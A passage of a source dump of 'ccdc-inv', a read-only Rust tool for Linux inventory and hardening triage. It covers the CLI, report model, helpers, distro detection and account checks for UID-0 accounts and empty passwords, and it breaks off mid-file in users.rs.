# ccdc-inv — Full Source

Exact dump of every source file, generated from the tree. See
`PROJECT_NOTES.md` for capabilities and `README.md` for the quickstart.

**25 files, 5282 lines total.**

## Contents
- [`Cargo.toml`](#cargo-toml)
- [`src/main.rs`](#src-main-rs)
- [`src/model.rs`](#src-model-rs)
- [`src/util.rs`](#src-util-rs)
- [`src/osdetect.rs`](#src-osdetect-rs)
- [`src/checks/mod.rs`](#src-checks-mod-rs)
- [`src/checks/system.rs`](#src-checks-system-rs)
- [`src/checks/users.rs`](#src-checks-users-rs)
- [`src/checks/accounts.rs`](#src-checks-accounts-rs)
- [`src/checks/creds.rs`](#src-checks-creds-rs)
- [`src/checks/ports.rs`](#src-checks-ports-rs)
- [`src/checks/services.rs`](#src-checks-services-rs)
- [`src/checks/persistence.rs`](#src-checks-persistence-rs)
- [`src/checks/schedule.rs`](#src-checks-schedule-rs)
- [`src/checks/integrity.rs`](#src-checks-integrity-rs)
- [`src/checks/config.rs`](#src-checks-config-rs)
- [`src/checks/settings.rs`](#src-checks-settings-rs)
- [`src/checks/apps.rs`](#src-checks-apps-rs)
- [`src/watch/mod.rs`](#src-watch-mod-rs)
- [`src/watch/snapshot.rs`](#src-watch-snapshot-rs)
- [`src/watch/procs.rs`](#src-watch-procs-rs)
- [`src/watch/conns.rs`](#src-watch-conns-rs)
- [`src/watch/logs.rs`](#src-watch-logs-rs)
- [`examples/tlisten.rs`](#examples-tlisten-rs)
- [`examples/tconnect.rs`](#examples-tconnect-rs)

## `Cargo.toml`

```toml
[package]
name = "ccdc-inv"
version = "0.1.0"
edition = "2024"

[profile.release]
strip = true
lto = true
codegen-units = 1
panic = "abort"

[dependencies]
libc = "0.2"
pwhash = "1.0.0"
serde = { version = "1.0.230", features = ["derive"] }
serde_json = "1.0.157"
yescrypt = "0.1.0"
```

## `src/main.rs`

```rust
//! ccdc-inv: read-only Linux inventory & hardening-triage tool.
//!
//! One static binary; detects the distro and runs the matching checks.
//! It never changes the system — it only reads files, runs read-only
//! commands, and writes its own JSON report when asked.
//!
//! Usage:
//!   ccdc-inv                 Run checks, print summary, write report JSON.
//!   ccdc-inv -o report.json  Choose the output path.
//!   ccdc-inv --no-save       Print only; do not write JSON.
//!   ccdc-inv --no-color      Disable ANSI colors.
//!   ccdc-inv diff OLD NEW    Compare two report JSON files.
//!   ccdc-inv --help

mod checks;
mod model;
mod osdetect;
mod util;
mod watch;

use checks::Ctx;
use model::{sort_findings, Finding, Report, Severity};
use std::process::ExitCode;

const VERSION: &str = env!("CARGO_PKG_VERSION");

/// INFO inventories that the terminal report prints as a single entry.
const COMPACT_TITLES: &[&str] = &[
    "System account",
    "Local group",
    "Local group without members",
    "Security setting",
    "Enabled service",
    "Enabled service not active",
    "Active service not enabled",
];

fn main() -> ExitCode {
    let args: Vec<String> = std::env::args().skip(1).collect();

    if args.iter().any(|a| a == "-h" || a == "--help") {
        print_help();
        return ExitCode::SUCCESS;
    }
    if args.first().map(|s| s.as_str()) == Some("diff") {
        return match diff_mode(&args[1..]) {
            Ok(code) => code,
            Err(e) => {
                eprintln!("diff error: {}", e);
                ExitCode::from(2)
            }
        };
    }
    if args.first().map(|s| s.as_str()) == Some("monitor") {
        return watch::run(&args[1..]);
    }

    // Parse run-mode flags.
    let mut out_path: Option<String> = None;
    let mut save = true;
    let mut color = std::io::IsTerminal::is_terminal(&std::io::stdout());
    let mut integrity_secs: u64 = 45;
    let mut i = 0;
    while i < args.len() {
        match args[i].as_str() {
            "-o" | "--output" => {
                i += 1;
                out_path = args.get(i).cloned();
            }
            "-t" | "--timeout" => {
                i += 1;
                match args.get(i).and_then(|s| s.parse::<u64>().ok()) {
                    Some(n) if n > 0 => integrity_secs = n,
                    _ => {
                        eprintln!("--timeout needs a positive number of seconds");
                        return ExitCode::from(2);
                    }
                }
            }
            "--no-save" => save = false,
            "--no-color" => color = false,
            "--color" => color = true,
            other => {
                eprintln!("unknown argument: {}", other);
                print_help();
                return ExitCode::from(2);
            }
        }
        i += 1;
    }

    let (host, family) = osdetect::detect();
    let ctx = Ctx {
        family,
        is_root: host.running_as_root,
        integrity_timeout: std::time::Duration::from_secs(integrity_secs),
    };

    let mut findings = checks::run_all(&ctx);
    sort_findings(&mut findings);

    let report = Report { tool_version: VERSION.to_string(), host, findings };

    print_report(&report, color);

    if save {
        let path = out_path.unwrap_or_else(|| {
            format!(
                "inv_{}_{}.json",
                sanitize(&report.host.hostname),
                report.host.timestamp_unix
            )
        });
        match serde_json::to_string_pretty(&report) {
            Ok(json) => match std::fs::write(&path, json) {
                Ok(_) => println!("\nReport written to {}", path),
                Err(e) => eprintln!("\nCould not write {}: {}", path, e),
            },
            Err(e) => eprintln!("\nCould not serialize report: {}", e),
        }
    }

    // Exit code reflects worst severity, useful for scripting.
    let c = report.counts();
    if c[0] > 0 {
        ExitCode::from(10) // critical
    } else if c[1] > 0 {
        ExitCode::from(11) // high
    } else {
        ExitCode::SUCCESS
    }
}

fn sanitize(s: &str) -> String {
    s.chars()
        .map(|c| if c.is_ascii_alphanumeric() || c == '-' || c == '_' { c } else { '_' })
        .collect()
}

fn print_report(report: &Report, color: bool) {
    let h = &report.host;
    let bold = if color { "\x1b[1m" } else { "" };
    let dim = if color { "\x1b[2m" } else { "" };
    let reset = if color { "\x1b[0m" } else { "" };

    println!("{}== ccdc-inv v{} =={}", bold, report.tool_version, reset);
    println!("Host:    {} ({})", h.hostname, h.os_pretty);
    println!("Kernel:  {}", h.kernel);
    println!(
        "Family:  {}   Root: {}",
        h.family,
        if h.running_as_root { "yes" } else { "NO (some checks skipped)" }
    );
    println!("Time:    {}", h.timestamp_human);
    println!();

    // Summary line.
    let c = report.counts();
    let names = ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO", "SKIPPED"];
    let sevs = [
        Severity::Critical,
        Severity::High,
        Severity::Medium,
        Severity::Low,
        Severity::Info,
        Severity::Skipped,
    ];
    let mut parts = Vec::new();
    for (idx, name) in names.iter().enumerate() {
        let col = if color { sevs[idx].color() } else { "" };
        parts.push(format!("{}{}: {}{}", col, name, c[idx], reset));
    }
    println!("{}Summary:{} {}", bold, reset, parts.join("  "));
    println!();

    // Findings, already sorted by severity.
    let mut rest = report.findings.as_slice();
    while let Some(f) = rest.first() {
        // Long inventories (groups, enabled services...) print as one entry;
        // the JSON report keeps one finding per item so `diff` stays precise.
        let run = if COMPACT_TITLES.contains(&f.title.as_str()) {
            rest.iter().take_while(|n| n.title == f.title && n.severity == f.severity).count()
        } else {
            1
        };
        let (group, tail) = rest.split_at(run);
        rest = tail;

        let col = if color { f.severity.color() } else { "" };
        println!(
            "{}[{:^8}]{} {}{}{}  {}",
            col,
            f.severity.label(),
            reset,
            bold,
            f.title,
            reset,
            dim_cat(&f.category, dim, reset),
        );
        if run > 1 {
            let items: Vec<&str> = group.iter().map(|g| g.detail.as_str()).collect();
            println!("           {}: {}", run, items.join("; "));
        } else if !f.detail.is_empty() {
            println!("           {}", f.detail);
        }
        if let Some(fix) = &f.remediation {
            println!("           {}fix:{} {}", dim, reset, fix);
        }
    }
}

fn dim_cat(cat: &str, dim: &str, reset: &str) -> String {
    format!("{}({}){}", dim, cat, reset)
}

fn diff_mode(args: &[String]) -> Result<ExitCode, String> {
    if args.len() != 2 {
        return Err("usage: ccdc-inv diff OLD.json NEW.json".to_string());
    }
    let old = load_report(&args[0])?;
    let new = load_report(&args[1])?;

    let old_keys: std::collections::HashSet<String> =
        old.findings.iter().map(|f| f.key()).collect();
    let new_keys: std::collections::HashSet<String> =
        new.findings.iter().map(|f| f.key()).collect();

    let added: Vec<&Finding> =
        new.findings.iter().filter(|f| !old_keys.contains(&f.key())).collect();
    let removed: Vec<&Finding> =
        old.findings.iter().filter(|f| !new_keys.contains(&f.key())).collect();

    println!("Diff {} -> {}", args[0], args[1]);
    println!("  old: {} findings    new: {} findings", old.findings.len(), new.findings.len());
    println!();

    println!("NEW since baseline ({}):", added.len());
    for f in &added {
        println!("  + [{}] {} :: {}", f.severity.label(), f.title, f.detail);
    }
    println!();
    println!("GONE since baseline ({}):", removed.len());
    for f in &removed {
        println!("  - [{}] {} :: {}", f.severity.label(), f.title, f.detail);
    }

    // Exit nonzero if anything new appeared at HIGH or CRITICAL.
    let urgent = added
        .iter()
        .any(|f| matches!(f.severity, Severity::Critical | Severity::High));
    Ok(if urgent { ExitCode::from(10) } else { ExitCode::SUCCESS })
}

fn load_report(path: &str) -> Result<Report, String> {
    let text = std::fs::read_to_string(path).map_err(|e| format!("{}: {}", path, e))?;
    serde_json::from_str(&text).map_err(|e| format!("{}: {}", path, e))
}

fn print_help() {
    println!(
        "ccdc-inv v{VERSION} — read-only Linux inventory & hardening triage

USAGE:
  ccdc-inv [OPTIONS]            Run all checks on this host
  ccdc-inv diff OLD NEW         Compare two saved JSON reports
  ccdc-inv monitor [OPTIONS]    Watch the host live for changes & intrusions

OPTIONS (inventory):
  -o, --output <FILE>     Write JSON report to FILE
  -t, --timeout <SECONDS> Budget for the package-integrity scan (default 45).
                          Raise it on a slow box (e.g. Arch) to let it finish.
      --no-save           Do not write a JSON report
      --no-color          Disable colored output
      --color             Force colored output
  -h, --help              Show this help

OPTIONS (monitor):
  -i, --interval <SECONDS>  Seconds between checks (default 15)
      --log <FILE>          Append JSON-line alerts here
                            (default ccdc-monitor_<host>.jsonl)
      --no-log              Stream alerts to the terminal only
      --cooldown <SECONDS>  Suppress re-alerting the same thing (default 600)
      --once                Establish a baseline, do one detection pass, exit
      --no-color/--color    Control colored output

The monitor records a silent baseline on its first tick, then alerts only on
NEW users/groups/ports/cron/timers/services/SUID/settings/app-config,
suspicious processes, port scans, SSH brute force, and web scanners. It never
changes the system.

The tool only reads the system and writes its own report/log. Run as root for
full coverage (reading /etc/shadow, other users' processes, etc.)."
    );
}
```

## `src/model.rs`

```rust
//! Core data model: findings, severity, and the overall report.

use serde::{Deserialize, Serialize};
use std::cmp::Ordering;

/// Severity label for a finding. Ordered so CRITICAL sorts first.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "UPPERCASE")]
pub enum Severity {
    Critical,
    High,
    Medium,
    Low,
    Info,
    /// A check that could not run (e.g. needed root, tool missing).
    Skipped,
}

impl Severity {
    pub fn rank(self) -> u8 {
        match self {
            Severity::Critical => 0,
            Severity::High => 1,
            Severity::Medium => 2,
            Severity::Low => 3,
            Severity::Info => 4,
            Severity::Skipped => 5,
        }
    }

    pub fn label(self) -> &'static str {
        match self {
            Severity::Critical => "CRITICAL",
            Severity::High => "HIGH",
            Severity::Medium => "MEDIUM",
            Severity::Low => "LOW",
            Severity::Info => "INFO",
            Severity::Skipped => "SKIPPED",
        }
    }

    /// ANSI color code for terminal output.
    pub fn color(self) -> &'static str {
        match self {
            Severity::Critical => "\x1b[1;37;41m", // white on red, bold
            Severity::High => "\x1b[1;31m",        // bold red
            Severity::Medium => "\x1b[1;33m",      // bold yellow
            Severity::Low => "\x1b[36m",           // cyan
            Severity::Info => "\x1b[0;37m",        // gray
            Severity::Skipped => "\x1b[2;37m",     // dim gray
        }
    }
}

/// A single observation. `title` is a short stable key used for diffing;
/// `detail` carries the specifics that may change run to run.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Finding {
    pub severity: Severity,
    /// Which check produced this (e.g. "users", "ports").
    pub category: String,
    /// Short, stable description. Keep specifics in `detail`.
    pub title: String,
    /// Specifics: the port number, the username, the file path, etc.
    #[serde(default)]
    pub detail: String,
    /// Optional remediation hint shown to the operator.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub remediation: Option<String>,
}

impl Finding {
    pub fn new(
        severity: Severity,
        category: &str,
        title: impl Into<String>,
        detail: impl Into<String>,
    ) -> Self {
        Finding {
            severity,
            category: category.to_string(),
            title: title.into(),
            detail: detail.into(),
            remediation: None,
        }
    }

    pub fn with_fix(mut self, fix: impl Into<String>) -> Self {
        self.remediation = Some(fix.into());
        self
    }

    /// Stable identity for diffing: category + title + detail.
    pub fn key(&self) -> String {
        format!("{}\u{1f}{}\u{1f}{}", self.category, self.title, self.detail)
    }
}

/// Sort in place: by severity, then category, then title, then detail.
pub fn sort_findings(findings: &mut [Finding]) {
    findings.sort_by(|a, b| {
        a.severity
            .rank()
            .cmp(&b.severity.rank())
            .then_with(|| a.category.cmp(&b.category))
            .then_with(|| a.title.cmp(&b.title))
            .then_with(|| a.detail.cmp(&b.detail))
    });
}

/// Metadata about the host and run.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct HostInfo {
    pub hostname: String,
    pub os_id: String,
    pub os_pretty: String,
    pub os_version: String,
    pub kernel: String,
    pub family: String,
    pub running_as_root: bool,
    pub timestamp_unix: u64,
    pub timestamp_human: String,
}

/// The full report: host info plus all findings.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Report {
    pub tool_version: String,
    pub host: HostInfo,
    pub findings: Vec<Finding>,
}

impl Report {
    /// Count findings at each severity rank, for the summary line.
    pub fn counts(&self) -> [usize; 6] {
        let mut c = [0usize; 6];
        for f in &self.findings {
            c[f.severity.rank() as usize] += 1;
        }
        c
    }
}

// Identity for the diff subcommand is the stable key only.
impl PartialEq for Finding {
    fn eq(&self, other: &Self) -> bool {
        self.key() == other.key()
    }
}
impl Eq for Finding {}
impl PartialOrd for Finding {
    fn partial_cmp(&self, other: &Self) -> Option<Ordering> {
        Some(self.cmp(other))
    }
}
impl Ord for Finding {
    fn cmp(&self, other: &Self) -> Ordering {
        self.key().cmp(&other.key())
    }
}
```

## `src/util.rs`

```rust
//! Shared helpers: safe file reads, bounded command execution, time, perms.
//!
//! Callers: `osdetect.rs` and every module under `src/checks/`.

use std::fs;
use std::io::Read;
use std::path::Path;
use std::process::{Command, Stdio};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

/// Read a whole file to a String, returning None on any error (missing,
/// permission denied, non-UTF8). Read-only; never creates or modifies.
pub fn read_file(path: impl AsRef<Path>) -> Option<String> {
    fs::read(path.as_ref()).ok().map(|b| String::from_utf8_lossy(&b).into_owned())
}

/// True if the path exists (file, dir, or symlink).
pub fn exists(path: impl AsRef<Path>) -> bool {
    path.as_ref().symlink_metadata().is_ok()
}

/// List directory entry names (not full paths). Empty on error.
pub fn list_dir(path: impl AsRef<Path>) -> Vec<String> {
    let mut out = Vec::new();
    if let Ok(rd) = fs::read_dir(path.as_ref()) {
        for e in rd.flatten() {
            if let Ok(n) = e.file_name().into_string() {
                out.push(n);
            }
        }
    }
    out
}

/// Result of a bounded command run.
pub struct CmdOut {
    /// Process exited 0. Kept for callers that care about exit status.
    #[allow(dead_code)]
    pub ok: bool,
    pub stdout: String,
    pub stderr: String,
    pub timed_out: bool,
}

/// Run a command with a wall-clock timeout, capturing stdout/stderr.
/// If it overruns, the child is killed and `timed_out` is set.
/// Never runs a shell; args are passed directly (no injection surface).
pub fn run(cmd: &str, args: &[&str], timeout: Duration) -> Option<CmdOut> {
    let mut child = Command::new(cmd)
        .args(args)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .ok()?;

    let deadline = Instant::now() + timeout;
    let mut timed_out = false;
    loop {
        match child.try_wait() {
            Ok(Some(_)) => break,
            Ok(None) => {
                if Instant::now() >= deadline {
                    let _ = child.kill();
                    let _ = child.wait();
                    timed_out = true;
                    break;
                }
                std::thread::sleep(Duration::from_millis(25));
            }
            Err(_) => return None,
        }
    }

    let mut stdout = String::new();
    let mut stderr = String::new();
    if let Some(mut o) = child.stdout.take() {
        let mut buf = Vec::new();
        let _ = o.read_to_end(&mut buf);
        stdout = String::from_utf8_lossy(&buf).into_owned();
    }
    if let Some(mut e) = child.stderr.take() {
        let mut buf = Vec::new();
        let _ = e.read_to_end(&mut buf);
        stderr = String::from_utf8_lossy(&buf).into_owned();
    }
    // Re-check status; after kill, wait was already called.
    let ok = !timed_out
        && child
            .wait()
            .map(|s| s.success())
            .unwrap_or(false);
    Some(CmdOut { ok, stdout, stderr, timed_out })
}

/// True if a program is found on PATH.
pub fn have(cmd: &str) -> bool {
    if let Some(paths) = std::env::var_os("PATH") {
        for dir in std::env::split_paths(&paths) {
            if exists(dir.join(cmd)) {
                return true;
            }
        }
    }
    false
}

/// Seconds since the Unix epoch.
pub fn now_unix() -> u64 {
    SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0)
}

/// Format a Unix timestamp as "YYYY-MM-DD HH:MM:SS" in UTC.
/// Uses the civil-from-days algorithm; no external crate.
pub fn fmt_unix(secs: u64) -> String {
    let days = (secs / 86_400) as i64;
    let rem = secs % 86_400;
    let (h, mi, s) = (rem / 3600, (rem % 3600) / 60, rem % 60);
    let (y, mo, d) = civil_from_days(days);
    format!("{:04}-{:02}-{:02} {:02}:{:02}:{:02} UTC", y, mo, d, h, mi, s)
}

/// Convert days-since-epoch to (year, month, day). Hinnant's algorithm.
fn civil_from_days(z: i64) -> (i64, u32, u32) {
    let z = z + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = z - era * 146_097; // [0, 146096]
    let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146_096) / 365; // [0, 399]
    let y = yoe + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100); // [0, 365]
    let mp = (5 * doy + 2) / 153; // [0, 11]
    let d = (doy - (153 * mp + 2) / 5 + 1) as u32; // [1, 31]
    let m = if mp < 10 { mp + 3 } else { mp - 9 } as u32; // [1, 12]
    (if m <= 2 { y + 1 } else { y }, m, d)
}

/// Recursively find files named `filename` under `base`, up to `max_depth`
/// directory levels. Skips symlinks. Returns full paths. Read-only.
pub fn find_files(base: &str, filename: &str, max_depth: u32) -> Vec<String> {
    let mut found = Vec::new();
    fn walk(dir: &Path, filename: &str, depth: u32, max: u32, out: &mut Vec<String>) {
        if depth > max || out.len() >= 100 {
            return;
        }
        let Ok(rd) = fs::read_dir(dir) else { return };
        for e in rd.flatten() {
            let p = e.path();
            let Ok(md) = p.symlink_metadata() else { continue };
            if md.file_type().is_symlink() {
                continue;
            }
            if md.is_dir() {
                walk(&p, filename, depth + 1, max, out);
            } else if p.file_name().map(|n| n == filename).unwrap_or(false) {
                out.push(p.to_string_lossy().into_owned());
            }
        }
    }
    if exists(base) {
        walk(Path::new(base), filename, 0, max_depth, &mut found);
    }
    found
}

/// Current effective UID (0 == root).
pub fn euid() -> u32 {
    // SAFETY: geteuid has no preconditions and cannot fail.
    unsafe { libc::geteuid() }
}

/// File mode bits (permission + type) via lstat, or None.
pub fn mode_of(path: impl AsRef<Path>) -> Option<u32> {
    use std::os::unix::fs::MetadataExt;
    path.as_ref().symlink_metadata().ok().map(|m| m.mode())
}

/// True if the file is world-writable (other-write bit set) and not a symlink.
pub fn world_writable(path: impl AsRef<Path>) -> bool {
    match mode_of(&path) {
        Some(m) => (m & 0o002) != 0 && (m & libc::S_IFMT as u32) != libc::S_IFLNK as u32,
        None => false,
    }
}
```

## `src/osdetect.rs`

```rust
//! Detect the distribution from /etc/os-release and classify its family.
//!
//! Caller: `main.rs` builds `HostInfo` from this, and check modules branch
//! on `Family` to pick the right package manager / init system.

use crate::model::HostInfo;
use crate::util;

/// Package-manager / init family that most checks branch on.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Family {
    /// Debian, Ubuntu, Mint, Lubuntu (apt / dpkg, systemd).
    Debian,
    /// Rocky, Fedora, Alma, RHEL, CentOS (dnf / rpm, systemd).
    Rhel,
    /// Alpine (apk, OpenRC, busybox).
    Alpine,
    /// Arch (pacman, systemd).
    Arch,
    /// Anything else: generic checks only.
    Unknown,
}

impl Family {
    pub fn as_str(self) -> &'static str {
        match self {
            Family::Debian => "debian",
            Family::Rhel => "rhel",
            Family::Alpine => "alpine",
            Family::Arch => "arch",
            Family::Unknown => "unknown",
        }
    }
}

/// Parse a KEY=VALUE os-release-style string into (id, id_like, version, pretty).
fn parse_os_release(text: &str) -> (String, String, String, String) {
    let mut id = String::new();
    let mut id_like = String::new();
    let mut version = String::new();
    let mut pretty = String::new();
    for line in text.lines() {
        let line = line.trim();
        let Some((k, v)) = line.split_once('=') else { continue };
        let v = v.trim().trim_matches('"').trim_matches('\'').to_string();
        match k.trim() {
            "ID" => id = v,
            "ID_LIKE" => id_like = v,
            "VERSION_ID" => version = v,
            "PRETTY_NAME" => pretty = v,
            _ => {}
        }
    }
    (id, id_like, version, pretty)
}

/// Map an ID / ID_LIKE pair to a Family.
fn classify(id: &str, id_like: &str) -> Family {
    let hay = format!("{} {}", id, id_like).to_lowercase();
    // Order matters: check specific tokens.
    const DEB: &[&str] = &["debian", "ubuntu", "linuxmint", "mint", "lubuntu", "pop", "kali"];
    const RH: &[&str] = &["rhel", "fedora", "rocky", "almalinux", "alma", "centos", "ol"];
    if hay.split_whitespace().any(|t| DEB.contains(&t)) {
        Family::Debian
    } else if hay.split_whitespace().any(|t| RH.contains(&t)) {
        Family::Rhel
    } else if hay.split_whitespace().any(|t| t == "alpine") {
        Family::Alpine
    } else if hay.split_whitespace().any(|t| t == "arch" || t == "archarm") {
        Family::Arch
    } else {
        Family::Unknown
    }
}

/// Read kernel release from /proc/sys/kernel/osrelease (fallback: uname).
fn kernel() -> String {
    if let Some(k) = util::read_file("/proc/sys/kernel/osrelease") {
        return k.trim().to_string();
    }
    if let Some(o) = util::run("uname", &["-r"], std::time::Duration::from_secs(2)) {
        return o.stdout.trim().to_string();
    }
    "unknown".to_string()
}

/// Read the hostname.
fn hostname() -> String {
    for p in ["/proc/sys/kernel/hostname", "/etc/hostname"] {
        if let Some(h) = util::read_file(p) {
            let h = h.trim();
            if !h.is_empty() {
                return h.to_string();
            }
        }
    }
    "unknown".to_string()
}

/// Build HostInfo and return it together with the Family.
pub fn detect() -> (HostInfo, Family) {
    // /etc/os-release is the standard; /usr/lib/os-release is the fallback.
    let text = util::read_file("/etc/os-release")
        .or_else(|| util::read_file("/usr/lib/os-release"))
        .unwrap_or_default();
    let (id, id_like, version, pretty) = parse_os_release(&text);
    let family = classify(&id, &id_like);

    let os_id = if id.is_empty() { "unknown".to_string() } else { id };
    let os_pretty = if pretty.is_empty() {
        os_id.clone()
    } else {
        pretty
    };

    let now = util::now_unix();
    let info = HostInfo {
        hostname: hostname(),
        os_id,
        os_pretty,
        os_version: version,
        kernel: kernel(),
        family: family.as_str().to_string(),
        running_as_root: util::euid() == 0,
        timestamp_unix: now,
        timestamp_human: util::fmt_unix(now),
    };
    (info, family)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn classifies_known_distros() {
        assert_eq!(classify("ubuntu", "debian"), Family::Debian);
        assert_eq!(classify("linuxmint", "ubuntu debian"), Family::Debian);
        assert_eq!(classify("rocky", "rhel centos fedora"), Family::Rhel);
        assert_eq!(classify("fedora", ""), Family::Rhel);
        assert_eq!(classify("alpine", ""), Family::Alpine);
        assert_eq!(classify("arch", ""), Family::Arch);
        assert_eq!(classify("nixos", ""), Family::Unknown);
    }

    #[test]
    fn parses_os_release() {
        let s = "ID=ubuntu\nID_LIKE=debian\nVERSION_ID=\"22.04\"\nPRETTY_NAME=\"Ubuntu 22.04\"\n";
        let (id, like, ver, pretty) = parse_os_release(s);
        assert_eq!(id, "ubuntu");
        assert_eq!(like, "debian");
        assert_eq!(ver, "22.04");
        assert_eq!(pretty, "Ubuntu 22.04");
    }
}
```

## `src/checks/mod.rs`

```rust
//! Check registry. Each submodule contributes findings to the report.
//!
//! Caller: `main.rs::run()` calls `run_all()`.

use crate::model::Finding;
use crate::osdetect::Family;

pub mod accounts;
pub mod apps;
pub mod config;
pub mod creds;
pub mod integrity;
pub mod persistence;
pub mod ports;
pub mod schedule;
pub mod services;
pub mod settings;
pub mod system;
pub mod users;

/// Context passed to every check.
pub struct Ctx {
    pub family: Family,
    pub is_root: bool,
    /// Wall-clock budget for the (slow) package-integrity scan.
    pub integrity_timeout: std::time::Duration,
}

/// Run every check module and collect all findings.
pub fn run_all(ctx: &Ctx) -> Vec<Finding> {
    let mut f = Vec::new();
    system::run(ctx, &mut f);
    users::run(ctx, &mut f);
    accounts::run(ctx, &mut f);
    ports::run(ctx, &mut f);
    services::run(ctx, &mut f);
    persistence::run(ctx, &mut f);
    schedule::run(ctx, &mut f);
    integrity::run(ctx, &mut f);
    config::run(ctx, &mut f);
    settings::run(ctx, &mut f);
    creds::run(ctx, &mut f);
    apps::run(ctx, &mut f);
    f
}
```

## `src/checks/system.rs`

```rust
//! System facts: identity, kernel, network addresses, uptime.
//! These are mostly INFO; they orient the operator.
//!
//! Caller: `checks::run_all`.

use super::Ctx;
use crate::model::{Finding, Severity};
use crate::util;

pub fn run(_ctx: &Ctx, out: &mut Vec<Finding>) {
    // Uptime (seconds -> human) from /proc/uptime.
    if let Some(up) = util::read_file("/proc/uptime") {
        if let Some(first) = up.split_whitespace().next() {
            if let Ok(secs) = first.parse::<f64>() {
                let s = secs as u64;
                let (d, h, m) = (s / 86400, (s % 86400) / 3600, (s % 3600) / 60);
                out.push(Finding::new(
                    Severity::Info,
                    "system",
                    "Uptime",
                    format!("{}d {}h {}m", d, h, m),
                ));
            }
        }
    }

    // IPv4 addresses from /proc/net/fib_trie (LOCAL entries), dependency-free.
    let addrs = ipv4_addrs();
    if !addrs.is_empty() {
        out.push(Finding::new(
            Severity::Info,
            "system",
            "IPv4 addresses",
            addrs.join(", "),
        ));
    }

    // Logged-in users right now, from `who` if available.
    if util::have("who") {
        if let Some(o) = util::run("who", &[], std::time::Duration::from_secs(3)) {
            let n = o.stdout.lines().filter(|l| !l.trim().is_empty()).count();
            if n > 0 {
                out.push(Finding::new(
                    Severity::Info,
                    "system",
                    "Active login sessions",
                    format!("{} session(s): {}", n, o.stdout.trim().replace('\n', "; ")),
                ));
            }
        }
    }
}

/// Parse non-loopback IPv4 addresses from /proc/net/fib_trie.
/// Entries marked `/32 host LOCAL` are this host's own addresses.
fn ipv4_addrs() -> Vec<String> {
    let Some(text) = util::read_file("/proc/net/fib_trie") else {
        return Vec::new();
    };
    let mut out = Vec::new();
    let mut last_ip: Option<String> = None;
    for line in text.lines() {
        let t = line.trim();
        if let Some(rest) = t.strip_prefix("|-- ") {
            last_ip = Some(rest.trim().to_string());
        } else if t.contains("/32 host LOCAL") {
            if let Some(ip) = last_ip.take() {
                if ip != "127.0.0.1" && !out.contains(&ip) {
                    out.push(ip);
                }
            }
        }
    }
    out
}
```

## `src/checks/users.rs`

```rust
//! User/account checks: UID-0 accounts, password state, sudoers, SSH keys.
//!
//! Caller: `checks::run_all`.

use super::Ctx;
use crate::model::{Finding, Severity};
use crate::util;

/// A parsed /etc/passwd row (fields we care about).
pub(super) struct PwEnt {
    pub(super) name: String,
    pub(super) uid: u32,
    pub(super) gid: u32,
    pub(super) home: String,
    pub(super) shell: String,
}

pub(super) fn parse_passwd() -> Vec<PwEnt> {
    let mut v = Vec::new();
    let Some(text) = util::read_file("/etc/passwd") else {
        return v;
    };
    for line in text.lines() {
        let f: Vec<&str> = line.split(':').collect();
        if f.len() < 7 {
            continue;
        }
        let (Ok(uid), Ok(gid)) = (f[2].parse::<u32>(), f[3].parse::<u32>()) else {
            continue;
        };
        v.push(PwEnt {
            name: f[0].to_string(),
            uid,
            gid,
            home: f[5].to_string(),
            shell: f[6].to_string(),
        });
    }
    v
}

/// Shells considered "interactive login" shells.
pub(super) fn is_login_shell(shell: &str) -> bool {
    let base = shell.rsplit('/').next().unwrap_or(shell);
    matches!(
        base,
        "bash" | "sh" | "ash" | "zsh" | "ksh" | "dash" | "fish" | "tcsh" | "csh"
    )
}

pub fn run(ctx: &Ctx, out: &mut Vec<Finding>) {
    let pw = parse_passwd();

    // --- UID 0 accounts other than root ---
    for e in pw.iter().filter(|e| e.uid == 0 && e.name != "root") {
        out.push(
            Finding::new(
                Severity::Critical,
                "users",
                "Non-root account with UID 0",
                format!("{} (uid=0, shell={})", e.name, e.shell),
            )
            .with_fix(format!(
                "Backdoor-style account. Verify intent, then remove: userdel {}",
                e.name
            )),
        );
    }

    // --- Duplicate UIDs ---
    let mut seen: Vec<(u32, String)> = Vec::new();
    for e in &pw {
        if let Some((_, other)) = seen.iter().find(|(u, n)| *u == e.uid && *n != e.name) {
            out.push(Finding::new(
                Severity::High,
                "users",
                "Duplicate UID",
                format!("{} and {} share uid={}", e.name, other, e.uid),
            ));
        }
        seen.push((e.uid, e.name.clone()));
    }

    // --- Interactive accounts (uid 0 or >=1000) for awareness ---
    let logins: Vec<&PwEnt> = pw
        .iter()
        .filter(|e| (e.uid == 0 || e.uid >= 1000) && is_login_shell(&e.shell))
        .collect();
    if !logins.is_empty() {
        let names: Vec<String> = logins.iter().map(|e| e.name.clone()).collect();
        out.push(Finding::new(
            Severity::Info,
            "users",
            "Interactive user accounts",
            names.join(", "),
        ));
    }

    // --- /etc/shadow: empty or missing password hashes ---
    match util::read_file("/etc/shadow") {
        None => out.push(Finding::new(
            Severity::Skipped,
            "users",
            "Password state unreadable",
            if ctx.is_root {
                "/etc/shadow missing".to_string()
            } else {
                "need root to read /etc/shadow".to_string()
            },
        )),
        Some(shadow) => {
            for line in shadow.lines() {
                let f: Vec<&str> = line.split(':').collect();
                if f.len() < 2 {
                    continue;
                }
                let (user, hash) = (f[0], f[1]);
                if hash.is_empty() {
                    out.push(
                        Finding::new(
                            Severity::Critical,
                            "users",
                            "Account has empty password",
                            user.to_string(),
                        )
                        .with_fix(format!("Set or lock: passwd -l {}", user)),
                    );
                } else if hash == "!" || hash == "*" || hash.starts_with('!') {
                    // locked / no-login; fine.
                } else if !hash.starts_with('$') {
                    out.push(Finding::new(
                        Severity::Medium,
                        "users",
                        "Non-standard password hash",
